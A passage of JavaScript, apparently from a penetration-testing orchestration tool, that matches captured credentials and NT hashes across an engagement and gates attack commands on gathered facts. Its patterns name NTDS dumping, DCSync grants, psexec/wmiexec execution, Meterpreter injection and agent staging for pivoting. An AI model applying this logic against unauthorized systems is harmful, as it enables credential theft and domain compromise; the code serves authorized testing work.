    var frame = rc && rc._frame;
    if (frame && frame._vcHostMeta && frame._vcHostMeta.tgt === vcTgt) return frame._vcHostMeta;
    var allScoped = rc && Array.isArray(rc.allScopedFacts) ? rc.allScopedFacts : null;
    var tgtScope = vcTgt ? ('host:' + vcTgt) : '';
    var hostIsDc = !!(facts && (facts.has('ad.domain_controller') || facts.has('ad.dc_candidate') || facts.has('kerberos.reachable') || facts.has('port:88')));
    var targetDom = String((rc && rc.targetDomain) || (facts && facts.context && facts.context.targetDomain) || '').trim().toLowerCase().replace(/\.$/, '');
    var aliases = Object.create(null);
    if (vcTgt) aliases[vcTgt.toLowerCase()] = 1;
    var eng = rc && rc.engagement;
    if (eng && Array.isArray(eng.targets) && vcTgt) {
      for (var ti = 0; ti < eng.targets.length; ti++) {
        var t = eng.targets[ti];
        if (!t || (t.ip || t.id) !== vcTgt) continue;
        if (t.hostname) {
          var thn = String(t.hostname).trim().toLowerCase();
          aliases[thn] = 1;
          if (thn.indexOf('.') > 0) aliases[thn.split('.')[0]] = 1;
        }
      }
    }
    var scanFacts = (Array.isArray(facts && facts.facts) ? facts.facts : []).concat(Array.isArray(allScoped) ? allScoped : []);
    for (var sfi = 0; sfi < scanFacts.length; sfi++) {
      var sf = scanFacts[sfi];
      if (!sf || sf.state !== 'supported') continue;
      if (tgtScope && sf.scope && sf.scope !== tgtScope && sf.scope !== 'host:target') continue;
      if (/^(?:ad\.domain_controller|ad\.dc_candidate|kerberos\.reachable|port:88)$/.test(sf.kind)) hostIsDc = true;
      if (!targetDom && (sf.kind === 'ad.domain_known' || sf.kind === 'host.domain') && sf.value) {
        var dn = String(sf.value.domain || sf.value.name || '').trim().toLowerCase().replace(/\.$/, '');
        if (dn.indexOf('.') > 0 && dn !== 'workgroup') targetDom = dn;
      }
      if (sf.kind === 'host.hostname' && sf.value) {
        var fhn = String(sf.value.hostname || sf.value.name || '').trim().toLowerCase();
        if (fhn) {
          aliases[fhn] = 1;
          if (fhn.indexOf('.') > 0) aliases[fhn.split('.')[0]] = 1;
        }
      }
    }
    var meta = { tgt: vcTgt, tgtScope: tgtScope, hostIsDc: hostIsDc, targetDom: targetDom, aliases: aliases };
    if (frame) frame._vcHostMeta = meta;
    return meta;
  }

  function vcCredEquiv(credObj, facts) {
    var rc = facts && facts._resolvedContext;
    var eng = rc && rc.engagement;
    var frame = rc && rc._frame;
    var cObj = credObj || (rc && rc.credential) || null;
    var cId = (cObj && cObj.id) || (!credObj && facts && facts.context && facts.context.credentialId) || '';
    var cUser = cObj ? String(cObj.user || '').trim() : (!credObj && facts && facts.context ? String(facts.context.user || '').trim() : '');
    var uBare = cUser.replace(/^.*\\/, '').split('@')[0].toLowerCase();
    var cPw = cObj ? String(cObj.password || '').trim() : '';
    var normFn = root.OBOL && root.OBOL.facts && root.OBOL.facts.normNtHash;
    var effFn = root.OBOL && root.OBOL.facts && root.OBOL.facts.effectiveNtHash;
    var md4Fn = root.OBOL && root.OBOL.facts && root.OBOL.facts.ntHashFromCleartext;
    var fpFn = root.OBOL && root.OBOL.facts && root.OBOL.facts.fingerprint;
    var cNt = normFn ? normFn(cObj && cObj.nthash) : (cObj ? String(cObj.nthash || '').trim().toLowerCase() : '');
    if (cNt === '31d6cfe0d16ae931b73c59d7e0c089c0') cNt = '';
    var cEffNt = (effFn && cObj) ? effFn(cObj) : (cPw && md4Fn ? md4Fn(cPw) : cNt);
    if (cEffNt === '31d6cfe0d16ae931b73c59d7e0c089c0') cEffNt = '';
    var cDom = cObj ? String(cObj.domain || '').trim().toLowerCase().replace(/\.$/, '') : '';
    var isExplicitLocal = !!(cObj && (cObj.accountType === 'local' || (cObj.forHost && cObj.method !== 'briefing' && cObj.source !== 'briefing' && (!cObj.domain || cObj.inferredDomain))));
    var isExplicitDomain = !!(cObj && cObj.domain && !cObj.inferredDomain && !isExplicitLocal);
    var cacheKey = cId + '|' + uBare + '|' + cEffNt + '|' + (isExplicitLocal ? 'L' : (isExplicitDomain ? 'D' : 'A'));
    if (frame && frame._vcEquivCache && frame._vcEquivCache[cacheKey]) return frame._vcEquivCache[cacheKey];
    var equivIds = Object.create(null);
    var equivFps = Object.create(null);
    var equivSecFps = Object.create(null);
    var equivTokens = [];
    function addToken(tok) {
      var tl = String(tok || '').trim().toLowerCase();
      if (tl && equivTokens.indexOf(tl) < 0) equivTokens.push(tl);
    }
    if (cId) equivIds[cId] = 1;
    if (cObj && Array.isArray(cObj.altIds)) cObj.altIds.forEach(function (ai) { if (ai) equivIds[ai] = 1; });
    if (cObj && cObj.credentialFingerprint) equivFps[cObj.credentialFingerprint] = 1;
    if (cObj && Array.isArray(cObj.altFingerprints)) cObj.altFingerprints.forEach(function (af) { if (af) equivFps[af] = 1; });
    if (cPw) addToken(cPw);
    if (cNt) addToken(cNt);
    if (cEffNt) addToken(cEffNt);
    if (fpFn) {
      if (cPw) {
        equivSecFps[fpFn('pw:' + cPw)] = 1;
        if (cObj && cObj.password && String(cObj.password) !== cPw) equivSecFps[fpFn('pw:' + String(cObj.password))] = 1;
      }
      if (cNt) {
        equivSecFps[fpFn('nt:' + cNt)] = 1;
        equivSecFps[fpFn('pw:' + cNt)] = 1;
      }
      if (cEffNt) {
        equivSecFps[fpFn('nt:' + cEffNt)] = 1;
        equivSecFps[fpFn('pw:' + cEffNt)] = 1;
      }
    }
    if (cEffNt && uBare && eng && root.OBOL && root.OBOL.context && typeof root.OBOL.context.credentials === 'function') {
      var allSibs = (frame && frame.registry) || root.OBOL.context.credentials(eng);
      for (var si = 0; si < allSibs.length; si++) {
        var sc = allSibs[si];
        if (!sc || !sc.user) continue;
        var scBare = String(sc.user).trim().replace(/^.*\\/, '').split('@')[0].toLowerCase();
        if (scBare !== uBare) continue;
        var scEff = effFn ? effFn(sc) : '';
        if (!scEff || scEff !== cEffNt) continue;
        if (sc.id) equivIds[sc.id] = 1;
        if (Array.isArray(sc.altIds)) sc.altIds.forEach(function (ai2) { if (ai2) equivIds[ai2] = 1; });
        if (sc.credentialFingerprint) equivFps[sc.credentialFingerprint] = 1;
        if (Array.isArray(sc.altFingerprints)) sc.altFingerprints.forEach(function (af2) { if (af2) equivFps[af2] = 1; });
        var scPw = String(sc.password || '').trim();
        var scNt = normFn ? normFn(sc.nthash) : String(sc.nthash || '').trim().toLowerCase();
        if (scPw) {
          addToken(scPw);
          if (fpFn) {
            equivSecFps[fpFn('pw:' + scPw)] = 1;
            if (sc.password && String(sc.password) !== scPw) equivSecFps[fpFn('pw:' + String(sc.password))] = 1;
          }
        }
        if (scNt) {
          addToken(scNt);
          if (fpFn) {
            equivSecFps[fpFn('nt:' + scNt)] = 1;
            equivSecFps[fpFn('pw:' + scNt)] = 1;
          }
        }
      }
    }
    if (cEffNt && eng && Array.isArray(eng.activities) && md4Fn) {
      var actPws = (frame && frame.actPwByEffNt && frame.actPwByEffNt[cEffNt]) || null;
      if (actPws) {
        for (var api = 0; api < actPws.length; api++) {
          addToken(actPws[api]);
          if (fpFn) equivSecFps[fpFn('pw:' + actPws[api])] = 1;
        }
      } else {
        for (var ai = 0; ai < eng.activities.length; ai++) {
          var act = eng.activities[ai];
          if (!act) continue;
          var cmdStr = String(act.command || act.dispatch || '');
          var pwRe = /(?:^|\s)-p\s+(?:'([^']*)'|"([^"]*)"|(\S+))/g;
          var pm;
          while ((pm = pwRe.exec(cmdStr)) !== null) {
            var pwArg = pm[1] != null ? pm[1] : (pm[2] != null ? pm[2] : (pm[3] || ''));
            if (!pwArg || /^(?:<redacted>|\[redacted\]|\{\{password\}\})$/i.test(pwArg)) continue;
            if (md4Fn(pwArg) === cEffNt) {
              addToken(pwArg);
              if (fpFn) equivSecFps[fpFn('pw:' + pwArg)] = 1;
            }
          }
        }
      }
    }
    var eqObj = {
      cObj: cObj, cId: cId, uBare: uBare, cPw: cPw, cNt: cNt, cEffNt: cEffNt, cDom: cDom,
      isExplicitLocal: isExplicitLocal, isExplicitDomain: isExplicitDomain,
      hasPw: !!cPw || (!cNt && (!cObj || cObj.secretType !== 'NTHASH')),
      equivIds: equivIds, equivFps: equivFps, equivSecFps: equivSecFps, equivTokens: equivTokens
    };
    if (frame) {
      frame._vcEquivCache = frame._vcEquivCache || Object.create(null);
      frame._vcEquivCache[cacheKey] = eqObj;
    }
    return eqObj;
  }

  function vcSameRealm(credEq, f, v, hostMeta, isRealmSensitive) {
    if (!isRealmSensitive || !hostMeta || !hostMeta.targetDom || hostMeta.targetDom.indexOf('.') <= 0 || hostMeta.hostIsDc) return true;
    var fk = String((f && f.kind) || '');
    if (!(/^credential\.(?:validated|validation|authorization)$/.test(fk) || /\.authenticated$/.test(fk) || /^blocker\./.test(fk))) return true;
    var fDom = String((v && v.domain) || '').trim().toLowerCase().replace(/\.$/, '');
    if (!fDom) return true;
    var domShort = hostMeta.targetDom.split('.')[0];
    if (credEq.isExplicitLocal) {
      if (/^(?:winrm|rdp)$/i.test(String((v && v.service) || ''))) return true;
      if (fDom !== '.' && !hostMeta.aliases[fDom] && (fDom.indexOf('.') > 0 || fDom === domShort)) return false;
    } else if (credEq.isExplicitDomain) {
      var cDomShort = (credEq.cDom || domShort).split('.')[0];
      if (fDom === '.' || (fDom.indexOf('.') < 0 && fDom !== cDomShort && fDom !== domShort)) return false;
    }

    return true;
  }

  function vcFactMatchesCred(f, credEq, hostMeta, isRealmSensitive) {
    if (!f || !credEq) return false;
    var v = f.value || {};
    if (isRealmSensitive && !vcSameRealm(credEq, f, v, hostMeta, true)) return false;
    var fu0 = String(v.user || v.username || v.principal || v.identity || '').trim().replace(/^.*\\/, '').split('@')[0].toLowerCase();
    if (credEq.cId && v.credentialId) {
      if (credEq.equivIds[v.credentialId]) return true;
      if (!v.secretFingerprint && !v.password && !v.nthash && !v.hash) return false;
    }
    if (v.secretFingerprint && Object.keys(credEq.equivSecFps).length) {
      return !!credEq.equivSecFps[v.secretFingerprint] && (!credEq.uBare || !fu0 || fu0 === credEq.uBare);
    }
    if ((v.password || v.nthash || v.hash) && credEq.cEffNt && root.OBOL && root.OBOL.facts && root.OBOL.facts.effectiveNtHash) {
      var vEff = root.OBOL.facts.effectiveNtHash(v);
      if (vEff) return vEff === credEq.cEffNt && (!credEq.uBare || !fu0 || fu0 === credEq.uBare);
    }
    if (v.credentialFingerprint && credEq.equivFps[v.credentialFingerprint]) return true;
    if (credEq.cPw && v.password) return String(v.password) === credEq.cPw && (!credEq.uBare || !fu0 || fu0 === credEq.uBare);
    if (credEq.cNt && (v.nthash || v.hash)) return String(v.nthash || v.hash).toLowerCase() === credEq.cNt && (!credEq.uBare || !fu0 || fu0 === credEq.uBare);
    if (!fu0) return false;
    if ((credEq.cPw || credEq.cNt) && /^(?:su|sudo|local-runas)$/i.test(String(v.service || v.via || v.method || ''))) return false;
    return !credEq.uBare || fu0 === credEq.uBare;
  }

  function vcDomainAuthConclusive(credEq, facts, hostMeta) {
    if (!credEq || !credEq.uBare || !facts) return false;
    var rc = facts._resolvedContext;
    var allScoped = rc && Array.isArray(rc.allScopedFacts) ? rc.allScopedFacts : null;
    var factPool = (Array.isArray(facts.facts) ? facts.facts : []).concat(Array.isArray(allScoped) ? allScoped : []);
    for (var i = 0; i < factPool.length; i++) {
      var pf = factPool[i];
      if (!pf || (hostMeta.tgtScope && pf.scope && pf.scope.indexOf('host:') === 0 && pf.scope !== 'host:target' && pf.scope !== hostMeta.tgtScope)) continue;
      if (!vcFactMatchesCred(pf, credEq, hostMeta, true)) continue;
      var k = String(pf.kind || '');
      if (pf.state === 'supported' && (k === 'credential.validated' || /^(?:smb|winrm|ldap|mssql|rdp)\.authenticated$/.test(k))) {
        return true;
      }
      if ((pf.state === 'refuted' && k === 'credential.validation') || (pf.state === 'supported' && /^blocker\.(?:logon_failure|account_disabled|account_locked|password_expired)$/.test(k))) {
        if (!credEq.isExplicitLocal || hostMeta.hostIsDc) return true;
      }
    }
    var eng = rc && rc.engagement;
    if (eng && Array.isArray(eng.activities)) {
      for (var ai = 0; ai < eng.activities.length; ai++) {
        var act = eng.activities[ai];
        if (!act) continue;
        var aTgt = act.target || (/^host:/.test(act.scope || '') ? act.scope.slice(5) : '');
        var cmdLow = String(act.command || act.dispatch || '').toLowerCase();
        var outStr = String(act.output || act.stdout || '');
        var outLow = outStr.toLowerCase();
        if (hostMeta.tgt && aTgt !== hostMeta.tgt && cmdLow.indexOf(hostMeta.tgt.toLowerCase()) < 0 && outStr.indexOf(hostMeta.tgt) < 0) continue;
        if (cmdLow.indexOf(credEq.uBare) < 0 && outLow.indexOf(credEq.uBare) < 0) continue;
        if (credEq.equivTokens.length && !credEq.equivTokens.some(function (t) { return cmdLow.indexOf(t) >= 0 || outLow.indexOf(t) >= 0; })) continue;
        if (/(?:^|\s)--local-auth\b/i.test(cmdLow) && !hostMeta.hostIsDc) continue;
        var okind = (act.outcome && act.outcome.kind) || act.outcomeKind || '';
        if (okind === 'environment-error' || okind === 'parser-error') continue;
        if (okind === 'rejected' || okind === 'authorization-denied' || (okind === 'completed-negative' && (act.action_id || act.actionId) === 'validate-credential')) {
          if (/\b(?:nxc|netexec|crackmapexec|cme)\s+(?:smb|winrm|ldap|mssql|rdp)\b/i.test(cmdLow) || /^\s*(?:SMB|WINRM(?:-SSL)?|LDAP|MSSQL|RDP)\s+/im.test(outStr)) {
            return true;
          }
        }
      }
    }
    return false;
  }

  // Evidence-based command gating: a command is ONLY eligible if its prerequisites are justified by facts.
  function commandIsEligible(cmd, facts, action) {
    if (!cmd) return false;
    if (!facts) return true;
    if (action && facts.forAction) facts = facts.forAction(action, cmd);

    var runStr = String(cmd.run || '');
    if (action && action.id === 'windows-enum' && cmd.method === 'evil_winrm' && typeof facts.has === 'function' && facts.has('blocker.winrm_upload')) {
      return false;
    }
    var isLigoloWinrmHttpFallback = false;
    if (action && action.id === 'pivot-ligolo' && typeof facts.has === 'function') {
      var hasSmbAdminLig = facts.has('smb.authenticated') && (facts.has('access.admin') || facts.has('access.system'));
      var hasWinrmUploadErr = facts.has('blocker.winrm_upload');
      var isLinuxLig = facts.has('os.linux') || facts.has('foothold.linux');
      var isWinLig = !isLinuxLig && (facts.has('os.windows') || facts.has('foothold.windows') || facts.has('winrm.authenticated') || facts.has('smb.authenticated') || facts.has('access.system'));
      var isWinrmUploadPair = cmd.tool === 'evil-winrm'
        || (cmd.step_label === 'Connect Agent' && cmd.locus === 'onhost' && (cmd.requires_all || []).indexOf('winrm.authenticated') >= 0);
      if (isWinrmUploadPair && (hasSmbAdminLig || hasWinrmUploadErr)) {
        return false;
      }
      if (hasWinrmUploadErr && !hasSmbAdminLig && isWinLig) {
        if (cmd.step_label === 'Start Proxy' && !/\bhttp\.server\b/i.test(runStr)) {
          return false;
        }
        if ((cmd.step_label === 'Start Proxy' && /\bhttp\.server\b/i.test(runStr))
            || (cmd.step_label === 'Stage & Connect Agent' && /Windows\\Temp\\agent\.exe/i.test(runStr))) {
          isLigoloWinrmHttpFallback = true;
        }
      }
    }

    if (cmd.os) {
      var wantCmdOs = String(cmd.os).toLowerCase();
      var cmdOsFam = hostOsFamily(facts);
      var hasLinOs = cmdOsFam === 'linux' || facts.has('os.linux') || facts.has('foothold.linux');
      var hasWinOs = cmdOsFam === 'windows' || facts.has('os.windows') || facts.has('foothold.windows');
      if (wantCmdOs === 'windows' && hasLinOs && !hasWinOs) return false;
      if (wantCmdOs === 'linux' && hasWinOs && !hasLinOs) return false;
    }

    if (cmd.requires_admin) {
      var hasAdmin = facts.has('access.admin') || facts.has('access.system')
        || (commandExecutionLocus(cmd) === 'remote' && credentialProbeAllowed(action, facts));
      if (!hasAdmin) return false;
    }
    if (cmd.requires_share) {
      var hasShare = facts.has('smb.content_accessible') || facts.has('smb.readable_share') || facts.has('smb.shares');
      if (!hasShare) return false;
    }
    var credValsForElig = (cmd.method === 'local-admin' || (action && action.id === 'seimpersonate' && cmd.method === 'sigmapotato' && cmd.requires_all && cmd.requires_all.indexOf('credential.available') >= 0))
      ? ((typeof facts.values === 'function' ? facts.values('credential.available') : []) || [])
      : null;
    if (cmd.requires_all && cmd.requires_all.length) {
      for (var a = 0; a < cmd.requires_all.length; a++) {
        var reqKind = cmd.requires_all[a];
        if (!facts.has(reqKind)) return false;
        if (reqKind === 'credential.available' && credValsForElig) {
          var hasUsableReqCred = credValsForElig.some(function (cv) {
            return cv && !cv.unvalidatedOnTarget && !cv.speculativeCrossDomainReuse && (cv.user || cv.username);
          });
          if (!hasUsableReqCred) return false;
        }
      }
    }
    if (cmd.requires_any && cmd.requires_any.length) {
      var anyOk = isLigoloWinrmHttpFallback;
      if (!anyOk) {
        for (var y = 0; y < cmd.requires_any.length; y++) {
          if (facts.has(cmd.requires_any[y])) { anyOk = true; break; }
        }
      }
      if (!anyOk) return false;
    }
    if (cmd.exclude_when && cmd.exclude_when.length) {
      var rcEx = facts && facts._resolvedContext;
      var ovEx = rcEx && rcEx._frame && rcEx._frame.overviewFacts;
      var scopedEx = rcEx && rcEx.allScopedFacts;
      for (var ex = 0; ex < cmd.exclude_when.length; ex++) {
        var exKind = cmd.exclude_when[ex];
        if (isLigoloWinrmHttpFallback && (exKind === 'winrm.authenticated' || exKind === 'smb.authenticated')) continue;
        if (exKind === 'credential.available') {
          var credValsEx = (typeof facts.values === 'function' ? facts.values('credential.available') : []) || [];
          var hasUsableCredEx = credValsEx.some(function (cv) {
            return cv && !cv.unvalidatedOnTarget && !cv.speculativeCrossDomainReuse && (cv.user || cv.username);
          });
          if (hasUsableCredEx) return false;
          continue;
        }
        if (facts.has(exKind) || (ovEx && ovEx.has && ovEx.has(exKind))) return false;
        if (Array.isArray(scopedEx) && scopedEx.some(function (f) { return f && f.state === 'supported' && f.kind === exKind; })) return false;
      }
    }
    if (cmd.requires_port) {
      var reqPorts = Array.isArray(cmd.requires_port) ? cmd.requires_port : [cmd.requires_port];
      var portOk = false;
      var isEvilWinrmPort = (cmd.tool === 'evil-winrm' || /\bevil-winrm(?:-py)?\b/i.test(runStr));
      var isNxcWinrmPort = (cmd.tool === 'nxc' || cmd.tool === 'netexec') && /\bwinrm\b/i.test(runStr);
      var isWinrmOnhostFlagPort = isFlagHuntAction(action) && commandLocus(cmd) === 'onhost' && (cmd.tool === 'powershell' || cmd.tool === 'cmd');
      var winrmPortVals = typeof facts.values === 'function' ? (facts.values('winrm.reachable') || []) : [];
      for (var p = 0; p < reqPorts.length; p++) {
        if (facts.has('port:' + reqPorts[p])) { portOk = true; break; }
        if (reqPorts[p] === 3389 && (facts.has('rdp.authenticated') || facts.has('rdp.reachable') || facts.has('host.rdp_enabled'))) { portOk = true; break; }
        if (reqPorts[p] === 5985) {
          if (facts.has('host.winrm_enabled') || winrmPortVals.some(function (v) { return Number(v && v.port) === 5985; })) { portOk = true; break; }
          if ((isEvilWinrmPort || isNxcWinrmPort || isWinrmOnhostFlagPort)
            && (facts.has('port:5986') || facts.has('winrm.authenticated') || facts.has('winrm.reachable'))) {
            portOk = true; break;
          }
        }
        if (root.OBOL && root.OBOL.command && root.OBOL.command.openPorts) {
          var openPList = root.OBOL.command.openPorts(facts);
          if (openPList.indexOf(reqPorts[p]) >= 0) { portOk = true; break; }
          if (reqPorts[p] === 5985 && (isEvilWinrmPort || isNxcWinrmPort || isWinrmOnhostFlagPort) && openPList.indexOf(5986) >= 0) {
            portOk = true; break;
          }
        }
      }
      if (!portOk) return false;
    }

    // Inherent heuristics: commands requiring admin execution (nxc smb -x, wmiexec, psexec, smbexec)
    if (/(?:^|\s)(?:--ntds|-just-dc|-just-dc-ntlm)\b/i.test(runStr)) {
      var hasPortScanForNtds = facts.has('ports.open') || facts.has('scan.nmap.quick') || facts.has('scan.nmap.version') || facts.has('scan.nmap.full');
      if (hasPortScanForNtds && !isTargetDomainController(facts)) return false;
    }
    if (cmd.tool === 'bloodyad' || cmd.tool === 'impacket-dacledit') {
      var hasPortScanForLdapAcl = facts.has('ports.open') || facts.has('scan.nmap.quick') || facts.has('scan.nmap.version') || facts.has('scan.nmap.full');
      if (hasPortScanForLdapAcl && !isTargetDomainController(facts)) return false;
    }
    if (action && action.id === 'bloodyad-acl' && (/\badd\s+dcsync\b/i.test(runStr) || /\b-rights\s+DCSync\b/i.test(runStr))) {
      var canGrantDcsync = facts.has('ad.group_joined') || facts.has('ad.control_paths') || facts.has('ad.domain_control');
      if (!canGrantDcsync && typeof facts.values === 'function') {
        var domHints = {};
        (facts.values('ad.domain_known') || []).forEach(function (dv) {
          var dn = String((dv && (dv.domain || dv.name)) || '').trim().toLowerCase();
          if (dn) { domHints[dn] = 1; domHints[dn.split('.')[0]] = 1; }
        });
        canGrantDcsync = (facts.values('ad.acl_lead') || []).some(function (lv) {
          if (!lv) return false;
          var lTargets = Array.isArray(lv.targets) ? lv.targets : (lv.target ? [lv.target] : []);
          return lTargets.some(function (lt) {
            var s = String(lt || '').trim().toLowerCase();
            return s === 'the domain object' || /^dc=/i.test(s) || !!domHints[s];
          });
        }) || (facts.values('ad.attack_paths') || []).some(function (pv) {
          var hops = (pv && pv.path) || [];
          var nonMem = hops.filter(function (h) { return h && !/^memberof$/i.test(String(h.edge || '')); });
          var h1 = nonMem[0];
          return !!(h1 && (/^domain$/i.test(String(h1.to_kind || '')) || /^dc=/i.test(String(h1.to || ''))));
        });
      }
      if (!canGrantDcsync) return false;
    }
    if (/\bdiskshadow\b/i.test(runStr) && (!action || action.id !== 'sebackup-abuse')) {
      var hasDcForDiskshadow = isTargetDomainController(facts) || facts.has('privesc.sebackup');
      if (!hasDcForDiskshadow) return false;
    }
    if (/-M\s+backup_operator\b/i.test(runStr)) {
      if (!facts.has('privesc.sebackup')) return false;
    }
    if (/\bAzure-AD-Connect\.ps1\b/i.test(runStr) && (!action || action.id !== 'azuread-connect-dump')) {
      if (!facts.has('service.adsync') && !facts.has('ad.azure_connect')) return false;
    }
    if (cmd.tool === 'evil-winrm' || (cmd.tool === 'nxc' && /\bwinrm\b/i.test(runStr) && (!action || action.id !== 'validate-credential'))) {
      if (cmd.tool === 'evil-winrm') {
        if (/(?:^|\s)-c\s+\{\{cert_file\}\}/i.test(runStr) && !facts.has('credential.certificate')) return false;
        if (/(?:^|\s)-r\s+\{\{domain\}\}/i.test(runStr) && !/\s-u\b/i.test(runStr) && !facts.has('kerberos.tickets')) return false;
      }
      var hasWinrmPositive = facts.has('winrm.authenticated') || facts.has('access.admin') || facts.has('access.system') || facts.has('host.winrm_enabled');
      if (!hasWinrmPositive && Array.isArray(facts.facts)) {
        var winrmRefuted = facts.facts.some(function (f) {
          if (!f || !f.value) return false;
          var svc = String(f.value.service || '').toLowerCase();
          if (svc !== 'winrm') return false;
          return (f.kind === 'credential.validation' && (f.state === 'refuted' || f.value.outcome === 'rejected'))
            || (f.kind === 'blocker.logon_failure' && f.state === 'supported');
        });
        if (winrmRefuted) return false;
      }
    }
    if ((cmd.tool === 'nxc' && (runStr.indexOf('smb ') >= 0 || runStr.indexOf('wmi ') >= 0) && /\s-[xX]\s/.test(runStr))
        || ((cmd.tool === 'nxc' || cmd.tool === 'netexec') && /\bsmb\b/i.test(runStr) && /-M\s+met_inject\b/i.test(runStr))
        || cmd.tool === 'psexec'
        || cmd.tool === 'impacket-psexec' || cmd.tool === 'impacket-wmiexec' || cmd.tool === 'impacket-smbexec' || cmd.tool === 'impacket-atexec'
        || /\b(?:impacket-(?:psexec|wmiexec|smbexec|atexec)|psexec(?:\.py)?|wmiexec(?:\.py)?|smbexec(?:\.py)?|atexec(?:\.py)?)\b/i.test(runStr)
        || (/LocalAccountTokenFilterPolicy/i.test(runStr) && /\b(?:nxc|netexec)\s+(?:smb|wmi)\b/i.test(runStr))) {
      if (isUacFilteredAdmin(facts)) return false;
      var hasAdm = facts.has('access.admin') || facts.has('access.system');
      if (!hasAdm && !(commandExecutionLocus(cmd) === 'remote' && credentialProbeAllowed(action, facts))) return false;
    }
    // Inherent heuristics: hardcoded /Users or --spider Users require evidence of accessible share
    if (runStr.indexOf('/Users') >= 0 || runStr.indexOf('--spider Users') >= 0) {
      var hasSh = facts.has('smb.content_accessible') || facts.has('smb.readable_share') || facts.has('smb.shares');
      if (!hasSh) return false;
    }
    // NetExec's -M gpp_password hardcodes SYSVOL and ignores custom readable shares (e.g. Replication).
    // Once SMB shares have been enumerated, suppress -M gpp_password if SYSVOL is not readable.
    if (/-M\s+gpp_password\b/i.test(runStr) && (facts.has('smb.shares') || facts.has('smb.readable_share'))) {
      var sysvolReadable = (facts.values('smb.readable_share') || []).some(function (v) {
        return v && String(v.name || '').toUpperCase() === 'SYSVOL';
      }) || (facts.values('smb.shares') || []).some(function (v) {
        return ((v && v.shares) || []).some(function (s) {
          return s && String(s.name || '').toUpperCase() === 'SYSVOL' && (s.readable === true || (s.permission && s.permission.indexOf('READ') >= 0));
        });
      });
      if (!sysvolReadable) {
        var isUnauthGpp = /(?:^|\s)-u\s*(?:''|"")(?:\s|$)/i.test(runStr);
        if (isUnauthGpp || (!facts.has('credential.available') && !facts.has('smb.authenticated'))) {
          return false;
        }
        var hasCustomReadable = (facts.values('smb.readable_share') || []).some(function (v) {
          return v && v.name && String(v.name).toUpperCase() !== 'SYSVOL';
        });
        if (hasCustomReadable) return false;
      }
    }
    // When unauthenticated SAMR/LSARPC user/RID enumeration is proven denied over null session,
    // suppress remaining unauthenticated SAMR/RID commands until a credential is available.
    if (facts.has('blocker.samr_null_denied') && !facts.has('credential.available') && !facts.has('smb.authenticated')) {
      var isUnauthSamrCmd = ((/(?:^|\s)-(?:u|U)\s*(?:''|""|%)(?:\s|$)|\blookupsid(?:\.py)?\s+(?:guest|anonymous)@/i.test(runStr))
        && (/--rid-brute|--users|\benumdomusers\b|\blookupsid/i.test(runStr)))
        || /^\s*enum4linux(?:-ng)?\s+-(?:U|A|a)\b/i.test(runStr);
      if (isUnauthSamrCmd) return false;
    }
    // In-session on-host commands (cmd, powershell, sh, Rubeus, SharpHound, etc.) require an established
    // on-host session or administrative execution rights whenever the move offers remote alternatives.
    // Exception: on flag-hunt cards, keep Step 2 on-host flag dump commands eligible alongside Step 1
    // (evil-winrm / ssh / wmiexec) so the operator can see and copy both Step 1 and Step 2 at once.
    if (commandExecutionLocus(cmd) === 'onhost' && cmd.locus !== 'remote' && !isFlagHuntAction(action)) {
      var hasShellOrAdmin = facts.has('foothold.windows') || facts.has('foothold.linux') || facts.has('foothold.webshell')
        || facts.has('access.shell') || facts.has('access.admin_shell') || facts.has('access.desktop')
        || facts.has('winrm.authenticated') || facts.has('rdp.authenticated') || facts.has('ssh.authenticated')
        || facts.has('access.admin') || facts.has('access.system') || facts.has('access.root')
        || credentialProbeAllowed(action, facts);
      if (!hasShellOrAdmin) {
        var actionHasRemoteAlt = !action || ((action.commands || []).some(function (c) {
          return commandExecutionLocus(c) === 'remote';
        }));
        if (actionHasRemoteAlt) return false;
      }
    }
    if (cmd.local_auth_fallback) {
      var isHostDc = facts.has('ad.domain_controller') || facts.has('kerberos.reachable') || facts.has('port:88')
        || (Array.isArray(facts.facts) && facts.facts.some(function (f) {
          return f && f.state === 'supported' && f.kind === 'ad.dc_candidate' && /^host:/i.test(f.scope || '');
        }));
      if (isHostDc) {
        return false;
      }
      var rcLocal = facts._resolvedContext;
      var tDom = String((rcLocal && rcLocal.targetDomain) || '').trim();
      var hasAdDom = (tDom.indexOf('.') > 0 && tDom.toLowerCase() !== 'workgroup')
        || facts.has('ad.domain_known')
        || ((facts.values && facts.values('host.domain')) || []).some(function (v) {
          var dn = String((v && (v.domain || v.name)) || '').trim();
          return dn.indexOf('.') > 0 && dn.toLowerCase() !== 'workgroup';
        });
      if (!hasAdDom) return false;
      var boundLocalCred = rcLocal && rcLocal.credential;
      var isBareOrAdminLocal = !!(boundLocalCred && (!boundLocalCred.domain || boundLocalCred.accountType === 'local' || /^(?:administrator|admin)$/i.test(String(boundLocalCred.user || ''))));
      var hasHostHint = !!(boundLocalCred && (boundLocalCred.accountType === 'local' || (boundLocalCred.forHost && boundLocalCred.method !== 'briefing' && boundLocalCred.source !== 'briefing'))) || isBareOrAdminLocal;
      var domainAuthRejected = hasHostHint || facts.has('blocker.logon_failure');
      if (!domainAuthRejected && rcLocal && rcLocal.engagement && Array.isArray(rcLocal.engagement.activities)) {
        var cId = rcLocal.credentialId;
        var tgtHost = rcLocal.target || '';
        domainAuthRejected = rcLocal.engagement.activities.some(function (act) {
          if (!act || !act.outcome || !act.outcome.conclusive || act.outcome.kind !== 'rejected') return false;
          var actTgt = act.target || (/^host:/.test(act.scope || '') ? act.scope.slice(5) : '');
          if (tgtHost && actTgt && actTgt !== tgtHost) return false;
          var actCmd = String(act.command || act.dispatch || '');
          if (/(?:^|\s)--local-auth\b/i.test(actCmd) || !/\b(?:nxc|netexec|crackmapexec|cme)\s+smb\b/i.test(actCmd)) return false;
          var pc = act.context || (act.outcome && act.outcome.context) || {};
          return !cId || !pc.credentialId || pc.credentialId === cId;
        });
      }
      if (!domainAuthRejected) return false;
    }
    if (root.OBOL && root.OBOL.command && root.OBOL.command.commandPortFeasible) {
      var checkPortFeasible = (action && action.id === 'validate-credential')
        || (commandLocus(cmd) === 'remote' && (!/\{\{(?:dc_ip|dc|dc_fqdn|internal_host|pivot_host)\}\}/.test(runStr) || /\{\{target\}\}/.test(runStr)));
      if (checkPortFeasible && root.OBOL.command.commandPortFeasible(cmd, facts).feasible === false) return false;
    }
    if (action && action.id === 'validate-credential') {
      var rcVal = facts._resolvedContext;
      var boundCred = rcVal && rcVal.credential;
      var availVals = (facts.values && facts.values('credential.available')) || [];
      var hasPw = boundCred ? !!boundCred.password : availVals.some(function (v) { return !!(v && (v.password || v.secret)); });
